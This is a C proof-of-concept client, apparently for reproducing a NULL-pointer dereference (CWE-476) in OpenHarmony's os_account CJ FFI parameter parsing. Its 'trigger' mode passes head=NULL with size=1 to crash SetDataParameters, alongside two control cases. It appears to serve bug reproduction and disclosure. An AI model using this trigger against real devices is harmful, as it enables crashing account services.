/* Malformed-input client for the OpenHarmony os_account CJ FFI parameter parse.
 *
 * Case: osaccount_cj_setdataparameters_null_head (CWE-476)
 * Source: base/account/os_account/frameworks/appaccount/cj/src/appaccount_parameter_parse.cpp:162
 *         void SetDataParameters(CArrParameters parameters, WantParams &wantP)
 *         {
 *             for (int i = 0; i < parameters.size; i++) {
 *                 auto head = parameters.head + i;
 *                 if (head->key == nullptr) { continue; }   // head never checked
 *                 ...
 *         }
 *
 * CArrParameters is a CJ struct {CParameters *head; int64_t size;} filled by
 * the caller. Passing {head=NULL, size>0} makes parameters.head + i a small
 * address and head->key dereferences it. Reachable from two exported entries:
 *   FfiAppAccountAppAccountManagerVerifyCredential       -> ParseContextForVerifyCredential
 *   FfiAppAccountAppAccountManagerSetAuthenticatorProperties -> ParseContextForSetAuthenticatorProperties
 * whose call sites only test size != 0 before calling SetDataParameters.
 *
 * This client dlopens the rebuilt library (the CJ FFI library for os_account
 * is not produced by this tree's build) and calls the harness shim
 * wt_set_data_parameters(head, size), which forwards to OH's real
 * SetDataParameters with a real AAFwk::WantParams.
 *
 *   ./poc_osaccount <libappaccount_parse_rt.so> trigger|control|control0
 *     trigger  : head=NULL, size=1  -> expect SIGSEGV
 *     control  : valid one-element array -> normal return
 *     control0 : head=NULL, size=0  -> loop not entered, normal return
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef struct {
    int8_t valueType;
    char *key;
    void *value;
    int64_t size;
} CParametersStub;

int main(int argc, char **argv)
{
    if (argc != 3) {
        fprintf(stderr, "usage: %s <lib.so> trigger|control|control0\n", argv[0]);
        return 2;
    }
    void *lib = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!lib) {
        fprintf(stderr, "load_error=%s\n", dlerror());
        return 3;
    }
    int (*set_params)(void *, long long) = (int (*)(void *, long long))dlsym(lib, "wt_set_data_parameters");
    if (!set_params) {
        fprintf(stderr, "missing wt_set_data_parameters\n");
        return 4;
    }

    static int32_t ival = 7;
    static CParametersStub one = {0 /* I32_TYPE */, "k", &ival, 0};
    void *head = &one;
    long long size = 1;
    if (!strcmp(argv[2], "trigger")) {
        head = NULL;
    } else if (!strcmp(argv[2], "control0")) {
        head = NULL;
        size = 0;
    }
    printf("case=osaccount_setdataparameters_%s head=%s size=%lld\n", argv[2],
           head ? "valid" : "NULL", size);
    fflush(stdout);

    int rc = set_params(head, size);
    printf("case=osaccount_setdataparameters_%s returned=", argv[2]);
    printf("%d\n", rc);
    return 0;
}
